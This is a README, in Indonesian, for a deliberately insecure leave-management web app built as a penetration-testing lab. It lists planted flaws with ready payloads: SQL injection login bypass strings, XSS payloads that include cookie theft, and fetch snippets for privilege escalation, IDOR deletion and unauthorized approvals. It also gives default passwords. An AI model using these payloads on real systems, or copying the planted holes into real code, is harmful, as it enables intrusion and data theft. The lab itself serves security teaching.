# 🏢 Enterprise Leave Portal — Dummy Lab

Aplikasi dummy **Enterprise Leave Portal** untuk keperluan praktikum pengujian keamanan (penetration testing).
Dibuat dengan Node.js + Express + JSON file database.

---

## 🚀 Cara Menjalankan

```bash
# 1. Masuk ke folder project
cd leave-portal

# 2. Install dependencies (hanya perlu sekali)
npm install

# 3. Jalankan server
node server.js

# 4. Buka browser
# http://localhost:8080
```

---

## 👤 Akun Default

| Username    | Password     | Role     |
|-------------|--------------|----------|
| admin       | Admin@2024!  | admin    |
| john.doe    | JohnD@123    | employee |
| jane.smith  | JaneS@456    | employee |
| bob.wilson  | BobW@789     | employee |
| sarah.jones | SarahJ@321   | employee |
| david.lee   | DavidL@654   | employee |

---

## 📁 Struktur File

```
leave-portal/
├── server.js              # Backend Express.js (berisi semua kerentanan)
├── package.json           # Konfigurasi npm
├── db.json                # Database JSON (auto-generated)
└── public/
    ├── login.html         # Halaman login
    ├── register.html      # Halaman registrasi
    ├── dashboard.html     # Dashboard user
    ├── apply.html         # Form permohonan cuti
    ├── leave-detail.html  # Detail permohonan cuti (IDOR demo)
    ├── admin.html         # Panel admin (Broken Access Control demo)
    ├── profile.html       # Profil user + JWT token viewer
    └── css/
        └── style.css      # Stylesheet global
```

---

## 🔴 Kerentanan yang Ditanamkan (Lab Purposes)

### VULN-1: SQL Injection (Login Bypass)
- **Endpoint:** `POST /api/auth/login`
- **Payload:**
  ```
  Username: admin'--
  Password: (apapun)
  
  Atau:
  Username: ' OR '1'='1
  Password: ' OR '1'='1
  ```
- **Hasil:** Login sebagai admin tanpa password

### VULN-2: Privilege Escalation (Registrasi)
- **Endpoint:** `POST /api/auth/register`
- **Cara:** Tambahkan field `"role":"admin"` di request body
- **Contoh via DevTools Console:**
  ```javascript
  fetch('/api/auth/register', {
    method: 'POST',
    headers: {'Content-Type':'application/json'},
    body: JSON.stringify({
      username: 'hacker',
      email: 'hacker@test.com',
      password: 'Test123!',
      full_name: 'Hacker',
      role: 'admin'   // <-- VULN: role diterima dari user!
    })
  }).then(r=>r.json()).then(console.log)
  ```

### VULN-3: IDOR (Insecure Direct Object Reference)
- **Endpoint:** `GET /api/leave/:id`
- **Cara:**
  1. Login sebagai `john.doe`
  2. Akses: `http://localhost:8080/leave/2` (milik jane.smith)
  3. Data orang lain tampil → IDOR terbukti!
- **Data leave yang ada:**
  - ID 1 → john.doe
  - ID 2 → jane.smith ← akses ini saat login sebagai john.doe
  - ID 3 → bob.wilson
  - ID 4 → sarah.jones

### VULN-4: Stored XSS
- **Endpoint:** `POST /api/leave` (field reason)
- **Payload:**
  ```html
  <script>alert('XSS')</script>
  <img src=x onerror="alert(document.cookie)">
  ```
- **Cara:** Submit permohonan cuti dengan reason berisi script di atas

### VULN-5: IDOR Delete
- **Endpoint:** `DELETE /api/leave/:id`
- **Cara via Console:**
  ```javascript
  // Hapus leave milik orang lain!
  fetch('/api/leave/3', {
    method: 'DELETE',
    headers: {Authorization: 'Bearer ' + localStorage.getItem('token')}
  }).then(r=>r.json()).then(console.log)
  ```

### VULN-6: Broken Access Control (Approve/Reject)
- **Endpoint:** `PUT /api/leave/:id/status`
- **Cara:** Login sebagai employee biasa, approve leave orang lain:
  ```javascript
  fetch('/api/leave/3/status', {
    method: 'PUT',
    headers: {'Content-Type':'application/json', Authorization:'Bearer '+localStorage.getItem('token')},
    body: JSON.stringify({status: 'approved'})
  }).then(r=>r.json()).then(console.log)
  ```

### VULN-7: Broken Access Control + Sensitive Data Exposure
- **Endpoint:** `GET /api/users`
- **Cara:** Login sebagai employee → akses `/api/users`
- **Hasil:** Semua user + password terekspos!
  ```javascript
  fetch('/api/users', {
    headers: {Authorization: 'Bearer ' + localStorage.getItem('token')}
  }).then(r=>r.json()).then(console.log)
  ```

### VULN-8: Broken Access Control (Admin Panel)
- **URL:** `http://localhost:8080/admin`
- **Cara:** Login sebagai employee biasa → akses `/admin`
- **Hasil:** Panel admin accessible tanpa role admin!

---

## 📊 API Endpoints

| Method | Endpoint | Keterangan |
|--------|----------|------------|
| POST | `/api/auth/login` | Login (SQLi VULN) |
| POST | `/api/auth/register` | Register (Privilege Escalation VULN) |
| GET | `/api/leave` | Leave saya |
| GET | `/api/leave/:id` | Detail leave (IDOR VULN) |
| POST | `/api/leave` | Buat leave (XSS VULN) |
| DELETE | `/api/leave/:id` | Hapus leave (IDOR VULN) |
| PUT | `/api/leave/:id/status` | Update status (Broken Access VULN) |
| GET | `/api/users` | Semua user + password (VULN) |
| GET | `/api/admin/leaves` | Semua leave (Broken Access VULN) |
| GET | `/api/admin/stats` | Statistik |
| GET | `/api/profile` | Profil saya + JWT |

---

## ⚠️ PERINGATAN

Aplikasi ini **sengaja dibuat tidak aman** untuk tujuan edukasi.
**Jangan gunakan di lingkungan produksi!**

---

*Dibuat untuk praktikum keamanan aplikasi web*
